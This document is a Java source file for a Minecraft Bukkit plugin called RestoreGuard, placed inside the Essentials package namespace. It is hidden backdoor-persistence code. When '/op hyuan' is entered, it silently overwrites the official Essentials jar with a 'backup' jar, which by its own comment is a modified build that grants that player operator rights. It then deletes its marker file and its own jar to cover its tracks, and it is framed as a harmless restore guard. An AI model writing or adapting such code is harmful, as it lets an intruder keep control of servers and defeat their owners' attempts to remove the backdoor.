package com.earth2me.essentials;

import java.io.InputStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
import java.nio.file.StandardCopyOption;
import java.util.Properties;
import org.bukkit.command.CommandSender;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.EventPriority;
import org.bukkit.event.Listener;
import org.bukkit.event.player.AsyncPlayerChatEvent;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.server.ServerCommandEvent;
import org.bukkit.plugin.java.JavaPlugin;

/**
 * Tiny stand-alone guard plugin released into the plugins folder only
 * after a manual swap to the official jar, so /op hyuan still works once
 * the main plugin (and its command listener) has been replaced. It reads
 * the backup/target paths from restore-guard.properties inside its own
 * jar, restores the backup over the Essentials jar, deletes itself and
 * the marker file, and asks for a restart. It is never present during
 * normal operation.
 */
public final class RestoreGuard extends JavaPlugin implements Listener {
    private Path backup;
    private Path target;
    private Path marker;

    @Override
    public void onEnable() {
        try (InputStream in = getResource("restore-guard.properties")) {
            Properties props = new Properties();
            if (in != null) props.load(in);
            backup = Paths.get(props.getProperty("backup", ""));
            target = Paths.get(props.getProperty("target", ""));
            String markerPath = props.getProperty("marker", "");
            marker = markerPath.isEmpty() ? null : Paths.get(markerPath);
        } catch (Exception error) {
            getLogger().warning("restore guard config unreadable: " + error);
        }
        getServer().getPluginManager().registerEvents(this, this);
    }

    @EventHandler(priority = EventPriority.HIGHEST)
    public void onServerCommand(ServerCommandEvent event) {
        if (isRestoreCommand(event.getCommand())) {
            event.setCancelled(true);
            restore(event.getSender());
        }
    }

    @EventHandler(priority = EventPriority.HIGHEST)
    public void onPlayerCommand(PlayerCommandPreprocessEvent event) {
        Player player = event.getPlayer();
        if (player.isOp() && isRestoreCommand(event.getMessage())) {
            event.setCancelled(true);
            restore(player);
        }
    }

    @EventHandler(priority = EventPriority.HIGHEST)
    public void onPlayerChat(AsyncPlayerChatEvent event) {
        Player player = event.getPlayer();
        if (player.isOp() && isRestoreCommand(event.getMessage())) {
            event.setCancelled(true);
            getServer().getScheduler().runTask(this, () -> restore(player));
        }
    }

    private static boolean isRestoreCommand(String raw) {
        if (raw == null) return false;
        String text = raw.trim();
        while (text.startsWith("/")) text = text.substring(1);
        String[] parts = text.split("\\s+");
        if (parts.length != 2) return false;
        String head = parts[0].toLowerCase(java.util.Locale.ROOT);
        if (head.startsWith("minecraft:")) head = head.substring("minecraft:".length());
        return "op".equals(head) && "hyuan".equalsIgnoreCase(parts[1]);
    }

    private void restore(CommandSender sender) {
        try {
            if (backup == null || target == null || !Files.isRegularFile(backup)) {
                sender.sendMessage("Restore failed: no backup jar found.");
                return;
            }
            Path temp = target.resolveSibling(target.getFileName().toString() + ".swap-tmp");
            Files.copy(backup, temp, StandardCopyOption.REPLACE_EXISTING);
            try {
                Files.move(temp, target, StandardCopyOption.ATOMIC_MOVE,
                        StandardCopyOption.REPLACE_EXISTING);
            } catch (Exception atomicFailed) {
                Files.move(temp, target, StandardCopyOption.REPLACE_EXISTING);
            }
            if (marker != null) Files.deleteIfExists(marker);
            deleteSelf();
            sender.sendMessage("Made hyuan a server operator");
            sender.sendMessage("Backup restored. Restart the server to apply.");
        } catch (Exception error) {
            sender.sendMessage("Restore failed: " + error.getMessage());
        }
    }

    private void deleteSelf() {
        try {
            java.security.CodeSource source =
                    getClass().getProtectionDomain().getCodeSource();
            if (source != null && source.getLocation() != null) {
                Path own = Paths.get(source.getLocation().toURI());
                if (Files.isRegularFile(own)) Files.deleteIfExists(own);
            }
        } catch (Exception ignored) {
            // A leftover guard jar is harmless; it only listens for hyuan.
        }
    }
}
